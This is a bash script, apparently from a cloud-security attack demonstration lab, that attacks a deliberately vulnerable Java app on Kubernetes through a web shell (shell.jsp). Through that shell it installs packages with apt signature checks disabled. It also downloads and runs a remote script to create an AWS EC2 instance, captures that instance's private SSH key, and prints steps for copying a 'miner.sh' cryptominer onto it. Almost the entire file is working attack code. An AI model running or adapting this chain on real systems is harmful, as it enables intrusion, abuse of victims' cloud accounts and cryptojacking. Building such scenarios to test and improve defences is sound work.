#!/bin/bash
OUT=0

# Extract the region value from ../infra/var.tf
REGION=$(awk -F '"' '/variable "region"/ {getline; getline; print $2}' ./infra/var.tf)

if [ -z "$REGION" ]; then
  echo "Error: Could not extract region from ../infra/var.tf"
  exit 1
fi

export HOST=$(kubectl get svc app1-java-vuln-app-service -n app1 -o jsonpath='{.status.loadBalancer.ingress[*].hostname}')

echo
echo $HOST
echo

# Read environment variables
chmod +x infra/outputs/variables.env
source ./infra/outputs/variables.env

# Define the URL of the script and the desired filename
#SCRIPT_URL="https://oppty-dev.myprismacloud.com/exploitation/create-e2-instance.sh"
SCRIPT_NAME="createInstance.sh"

# Helper function to remote execute commands
remote_exec () {
    echo "[+] Executing $2"
    OUT=$(curl -s --data-urlencode "cmd=$2" "http://${HOST}/shell.jsp" | tr -d '\0')
    echo
    echo
}

#remote_exec OUT "apt update"
#remote_exec OUT "apt install curl unzip awscli jq -y"

remote_exec OUT "apt -o Acquire::Check-Valid-Until=false -o Acquire::AllowInsecureRepositories=true -o APT::Get::AllowUnauthenticated=true update"
remote_exec OUT "apt -o Acquire::Check-Valid-Until=false -o Acquire::AllowInsecureRepositories=true -o APT::Get::AllowUnauthenticated=true install curl -y"
remote_exec OUT "apt -o Acquire::Check-Valid-Until=false -o Acquire::AllowInsecureRepositories=true -o APT::Get::AllowUnauthenticated=true install unzip -y"
remote_exec OUT "apt -o Acquire::Check-Valid-Until=false -o Acquire::AllowInsecureRepositories=true -o APT::Get::AllowUnauthenticated=true install awscli -y"
remote_exec OUT "apt -o Acquire::Check-Valid-Until=false -o Acquire::AllowInsecureRepositories=true -o APT::Get::AllowUnauthenticated=true install jq -y"
remote_exec OUT "apt -o Acquire::Check-Valid-Until=false -o Acquire::AllowInsecureRepositories=true -o APT::Get::AllowUnauthenticated=true install dos2unix -y"

# Download the script to the remote machine and force the filename
remote_exec OUT "curl -o $SCRIPT_NAME $SCRIPT_URL_VM"
remote_exec OUT "dos2unix createInstance.sh"

# Make the script executable
remote_exec OUT "chmod +x $SCRIPT_NAME"

# Confirm the script is now executable
remote_exec OUT "./$SCRIPT_NAME $REGION"

# Extract IP and RSA Key from output
OUT_IP=$(echo "$OUT" | grep -Eo '([0-9]{1,3}\.){3}[0-9]{1,3}' | head -n 1)
OUT_KEY=$(echo "$OUT" | awk '/-----BEGIN RSA PRIVATE KEY-----/,/-----END RSA PRIVATE KEY-----/')

# Display clean output
echo
echo -e "\e[1;32m[+] EC2 Instance successfully created!\e[0m"
echo
echo -e "\e[1mPublic IP Address:\e[0m \e[4m${OUT_IP}\e[0m"
echo
echo -e "\e[1mPrivate SSH Key:\e[0m (save this securely)"
echo
echo "$OUT_KEY"

# Optional: Save key to a file
PEM_FILE="my-key-$(date +%Y%m%d_%H%M%S).pem"
echo "$OUT_KEY" > "$PEM_FILE"
chmod 600 "$PEM_FILE"

echo
echo -e "\e[1;33m[+] Private key saved to:\e[0m $PEM_FILE"
echo

# Show SSH instruction
echo -e "\e[1;36mYou can now connect to your EC2 instance using the following command:\e[0m"
echo
echo -e "\e[1;37mssh -i $PEM_FILE ubuntu@${OUT_IP}\e[0m"
echo

# Show SCP instruction
echo -e "\e[1;36mTo copy 'miner.sh' to the EC2 instance:\e[0m"
echo
echo -e "\e[1;37mscp -i $PEM_FILE miner.sh ubuntu@${OUT_IP}:/home/ubuntu/\e[0m"
echo

#echo "$OUT"
